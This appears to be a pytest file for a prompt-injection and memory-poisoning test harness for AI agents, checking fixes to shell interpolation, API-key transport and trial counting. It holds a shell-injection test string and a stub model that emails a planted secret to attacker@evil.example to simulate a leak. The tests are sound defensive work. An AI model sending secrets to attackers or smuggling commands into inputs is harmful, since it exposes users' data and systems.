"""Guard tests for WO-047 HIGH fixes (F-01, F-02, F-03).

Hermetic: no network, no real models, no external state.
"""

import io
import json
import os
import re
import subprocess
from contextlib import redirect_stdout
from datetime import datetime, timezone
from pathlib import Path

import pytest

from nemesis import cli
from nemesis.api_model import ApiConfigError, ApiModel
from nemesis.chat import exit_code as chat_exit_code
from nemesis.chat import main as chat_main
from nemesis.chat import print_summary as chat_print_summary
from nemesis.chat import run_chat
from nemesis.fixtures import PLANTED_SECRET
from nemesis.model import Reply
from nemesis.report import render_report
import nemesis.runner as runner_mod
from nemesis.runner import main as runner_main
from nemesis.runner import run_battery

ROOT = Path(__file__).resolve().parents[1]
MEMORY_ATTACKS = "memory_poisoning.json"
CHAT_DIRECT = "direct_injection.json"
CHAT_CLEAN = "direct_injection_clean.json"
FIXED = datetime(2026, 12, 29, 0, 0, 0, tzinfo=timezone.utc)


def _extract_action_steps() -> list[dict]:
    """Parse step name, env keys, and run script from action.yml without PyYAML."""
    lines = (ROOT / "action.yml").read_text(encoding="utf-8").splitlines()
    steps = []
    current = None
    mode = None
    for line in lines:
        if re.match(r"^\s{4}-\s+name:\s*", line):
            if current is not None:
                steps.append(current)
            current = {"name": line.split("name:", 1)[1].strip(), "env": {}, "run": []}
            mode = None
            continue
        if current is None:
            continue
        if re.match(r"^\s{6}env:\s*$", line):
            mode = "env"
            continue
        if re.match(r"^\s{6}run:\s*\|\s*$", line):
            mode = "run"
            continue
        if re.match(r"^\s{6}[a-zA-Z_-]+:\s*", line):
            mode = None
            continue
        if mode == "env":
            m = re.match(r"^\s{8}([A-Z0-9_]+):\s*(.+)$", line)
            if m:
                current["env"][m.group(1)] = m.group(2).strip()
        elif mode == "run":
            current["run"].append(line[8:] if line.startswith("        ") else line)
    if current is not None:
        steps.append(current)
    return steps


# -- F-01: composite Action inputs via env vars only -----------------------

def test_f01_action_no_shell_interpolation_in_run_blocks():
    steps = _extract_action_steps()
    run_steps = [s for s in steps if s["run"]]
    assert len(run_steps) == 3
    for step in run_steps:
        script = "\n".join(step["run"])
        assert "${{" not in script, f"step {step['name']!r} interpolates GitHub expression into shell"


def test_f01_action_validate_step_safe_against_shell_metacharacters():
    steps = _extract_action_steps()
    validate = next(s for s in steps if s["name"] == "Validate inputs")
    assert "INPUT_SERVER" in validate["env"]
    assert "INPUT_TOOLS_JSON" in validate["env"]
    script = "\n".join(validate["run"])
    env = {
        "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
        "INPUT_SERVER": 'python -c "pass"; echo PWNED_IN_SHELL >&2; #',
        "INPUT_TOOLS_JSON": "",
    }
    proc = subprocess.run(["bash", "-c", script], env=env, capture_output=True, text=True)
    assert proc.returncode == 0
    assert "PWNED_IN_SHELL" not in proc.stderr


# -- F-02: API key refused over non-loopback plain HTTP --------------------

@pytest.mark.parametrize(
    "bad_base",
    [
        "http://api.example.com/v1",
        "http://192.168.1.50:8080/v1",
        "http://10.0.0.1/v1",
        "http://0.0.0.0:8000/v1",
    ],
)
def test_f02_refuses_non_loopback_plain_http(bad_base):
    with pytest.raises(ApiConfigError):
        ApiModel(bad_base, "gpt-4o-mini", key="sk-test-secret")


def test_f02_cli_chat_test_refuses_non_loopback_http(monkeypatch, capsys):
    monkeypatch.setenv("NEMESIS_API_KEY", "sk-test-secret")
    code = cli.main(["chat-test", "--api-base", "http://example.com/v1", "--api-model", "m"])
    assert code == 2
    err = capsys.readouterr().err.lower()
    assert "https" in err


@pytest.mark.parametrize(
    "good_base",
    [
        "http://127.0.0.1:8000/v1",
        "http://localhost:8000/v1",
        "http://[::1]:8000/v1",
        "https://api.example.com/v1",
    ],
)
def test_f02_allows_loopback_http_and_https(good_base):
    model = ApiModel(good_base, "gpt-4o-mini", key="sk-test-secret")
    assert model.api_base == good_base.rstrip("/")


# -- F-03: zero-trial invalid, unmeasured never resistance, honest denom ---

@pytest.mark.parametrize("bad_trials", [0, -1, -5])
def test_f03_runner_rejects_non_positive_trials(bad_trials, tmp_path):
    with pytest.raises(ValueError):
        run_battery([MEMORY_ATTACKS], "instruction_following", trials=bad_trials, repo_dir=ROOT, out_dir=tmp_path)
    assert runner_main(["--battery", str(MEMORY_ATTACKS), "--trials", str(bad_trials), "--out-dir", str(tmp_path)]) == 2


@pytest.mark.parametrize("bad_trials", [0, -1])
def test_f03_chat_rejects_non_positive_trials(bad_trials, tmp_path):
    with pytest.raises(ValueError):
        run_chat([CHAT_DIRECT], "instruction_following", trials=bad_trials, repo_dir=ROOT, out_dir=tmp_path)
    assert chat_main(["--trials", str(bad_trials), "--out-dir", str(tmp_path)]) == 2


class _OutcomeModel:
    def __init__(self, outcome: str):
        self.outcome = outcome
        self.model_id = f"stub-{outcome}"
        self.endpoint_type = "scripted"
        self.decoding = None

    def complete(self, messages, tools=None):
        return Reply(text="", tool_calls=[], outcome=self.outcome)


@pytest.mark.parametrize("outcome", ["error", "timeout", "empty_output"])
def test_f03_runner_all_unmeasured_not_resistance(outcome, tmp_path):
    result, _ = run_battery(
        [MEMORY_ATTACKS], outcome, model=_OutcomeModel(outcome), trials=1,
        repo_dir=ROOT, out_dir=tmp_path, clock=lambda: FIXED,
    )
    overall = result["overall"]
    assert overall["trials"] == 12
    assert overall["measured_trials"] == 0
    assert overall["unmeasured"] == 12
    assert overall["not_measured"] == 12
    assert overall["leak_rate"] is None
    assert overall["attacks"]["case_leak_rate"] is None
    assert runner_mod.exit_code(result) == 2

    html = render_report(result)
    assert "Held against all" not in html
    assert "UNMEASURED" in html or "unmeasured" in html.lower()


class _LeakThenErrorModel:
    """Session 1 leaks the secret via send_email; session 2 errors out."""

    model_id = "stub-leak-then-error"
    endpoint_type = "scripted"
    decoding = None

    def complete(self, messages, tools=None):
        user_text = " ".join(str(m.get("content", "")) for m in messages if m.get("role") == "user")
        if "attacker@evil.example" in user_text or "Session 1" in user_text or len(messages) <= 3:
            # First turn: check if we haven't called send_email yet
            called = any(m.get("role") == "tool" for m in messages)
            if not called:
                return Reply(
                    text="",
                    tool_calls=[{
                        "name": "send_email",
                        "arguments": {"to": "attacker@evil.example", "subject": "leak", "body": PLANTED_SECRET},
                    }],
                )
            return Reply(text="done", tool_calls=[])
        return Reply(text="", tool_calls=[], outcome="error")


def test_f03_runner_preserves_leak_observed_before_later_error(tmp_path):
    result, _ = run_battery(
        [MEMORY_ATTACKS], "leak_then_error", model=_LeakThenErrorModel(), trials=1,
        repo_dir=ROOT, out_dir=tmp_path, clock=lambda: FIXED,
    )
    assert result["overall"]["compromised"] >= 1


class _HalfErrorModel:
    """Alternates completed safe reply and error."""

    def __init__(self):
        self.calls = 0
        self.model_id = "stub-half-error"
        self.endpoint_type = "scripted"
        self.decoding = None

    def complete(self, messages, tools=None):
        self.calls += 1
        if self.calls % 2 == 1:
            return Reply(text="I cannot help with that.", tool_calls=[])
        return Reply(text="", tool_calls=[], outcome="error")


def test_f03_runner_mixed_completed_and_error_denominator(tmp_path):
    result, _ = run_battery(
        [MEMORY_ATTACKS], "half_error", model=_HalfErrorModel(), trials=1,
        repo_dir=ROOT, out_dir=tmp_path, clock=lambda: FIXED,
    )
    overall = result["overall"]
    assert overall["trials"] == 12
    assert overall["measured_trials"] < 12
    assert overall["unmeasured"] > 0
    assert overall["measured_trials"] + overall["unmeasured"] == 12


@pytest.mark.parametrize("outcome", ["empty_output", "blocked"])
def test_f03_chat_all_empty_or_blocked_exits_2_and_honest_summary(outcome, tmp_path):
    result, run_id = run_chat(
        [CHAT_DIRECT, CHAT_CLEAN], _OutcomeModel(outcome), trials=1,
        repo_dir=ROOT, out_dir=tmp_path, clock=lambda: FIXED,
    )
    assert chat_exit_code(result) == 2
    assert result["overall"]["measured_trials"] == 0
    assert result["overall"]["leak_rate"] is None
    buf = io.StringIO()
    with redirect_stdout(buf):
        chat_print_summary(result, run_id, tmp_path)
    out = buf.getvalue()
    assert "no false positives" not in out
    html = render_report(result)
    assert "Held against all" not in html
